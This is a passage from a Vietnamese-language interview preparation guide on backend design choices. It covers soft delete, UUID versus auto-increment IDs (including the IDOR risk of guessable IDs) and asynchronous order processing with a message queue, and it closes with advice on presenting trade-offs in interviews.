- Query phải thêm `WHERE deleted_at IS NULL` ở mọi nơi
- Partial index giúp: `CREATE INDEX ON products(name) WHERE deleted_at IS NULL`
- Prisma middleware auto-add filter

**Decision:** Soft delete cho tất cả business entities. Hard delete cho:
- Temp files sau cleanup period
- User PII sau anonymization (xóa PII data, giữ record)
- Log data theo retention policy

---

## Q33: "Tại sao dùng UUID thay vì auto-increment Integer ID?"

| | Auto-increment | UUID |
|---|---|---|
| Predictability | Attacker đoán được next ID | Random, không đoán được |
| IDOR risk | `GET /orders/1001` → thử `1002` | UUID không enumerate được |
| Merge/sharding | ID conflict khi merge 2 DBs | Globally unique |
| Performance | Smaller, faster index (8 bytes) | Larger index (16 bytes) |
| Readability | Dễ đọc khi debug | Khó nhớ |

**Decision:** UUID v4 cho tất cả public-facing IDs. Auto-increment có thể dùng cho internal tables (outbox, audit_log) không expose qua API.

---

## Q34: "Message Queue cho order processing — tại sao không xử lý synchronous?"

**Synchronous:**
```
POST /orders → validate → check stock → write DB → charge payment → send email → 200 OK
Total: 50ms + 200ms + 100ms + 500ms = ~850ms per request
Concurrent: 100 users × 850ms = system overwhelmed
```

**Asynchronous với MQ:**
```
POST /orders → validate → decrement Redis stock → queue message → 200 OK (50ms)
Background worker: write DB + charge payment + send email (không ảnh hưởng response time)
```

**Trade-off:**
- Được: Fast response (50ms), resilient (worker retry), decouple producers/consumers
- Mất: Eventual consistency (order không immediately in DB), harder to debug
- User experience: "Đơn hàng đang xử lý" → Socket.IO notify khi done

---

> **Lưu ý khi interview:**
> 1. **Luôn bắt đầu bằng Context** — tại sao vấn đề này là vấn đề?
> 2. **Đề cập alternatives** trước khi nói decision — cho thấy bạn đã cân nhắc
> 3. **Nói trade-offs** — không có solution hoàn hảo
> 4. **Admit regret** — "Tôi sẽ đổi sang X nếu Y xảy ra" = bạn biết giới hạn của solution
> 5. **Connect to project** — "Trong project của tôi, điều này xảy ra ở Phase 7 khi..."
